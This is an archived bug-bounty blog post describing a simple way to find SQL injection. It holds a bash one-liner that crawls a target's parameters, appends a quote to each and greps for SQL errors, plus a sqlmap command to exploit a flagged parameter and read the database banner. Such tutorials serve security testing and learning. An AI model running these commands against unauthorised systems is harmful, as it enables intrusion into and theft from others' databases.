# How to find SQL Injection using a simple technique

- **Source URL:** https://0x3zzat.medium.com/how-to-find-sql-injection-using-a-simple-technique-bc7e8100a6f3?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20241113150658/https://0x3zzat.medium.com/how-to-find-sql-injection-using-a-simple-technique-bc7e8100a6f3
- **Fetched:** 2026-12-11
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/3114 (id 3114)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# How to find SQL Injection using a simple technique

## $

## Introduction :

In this article, I’ll explore how to find SQL Injection in a simple way and how to dump the database later using [sqlmap](https://github.com/sqlmapproject/sqlmap).

## Checking for SQL Injection Vulnerability :

1. We will use the below one-liner bash command

`$ echo "http://<target>/" | gau | uro | grep "\?" | sed "s/=.*/=A\'/" | uniq > params.txt; cat params.txt | httpx -mr ".*SQL.*|.*syntax.*|.*error.*"`

It seems we now have some endpoints that may be vulnerable to SQL injection.

Now we are going to the next step.

2\. Explore the endpoints.

Now, it seems from the response errors, these endpoints are vulnerable to SQL injection.

3\. Exploit the vulnerable endpoints we will going to use the sqlmap.

`$ sqlmap -u "http://<target>/sqli?param=A" -p param --dbms=MSSQL --level 1 --risk 1 --banner`

It seems that now we are able to get the database banner and exploit the SQL injection properly.
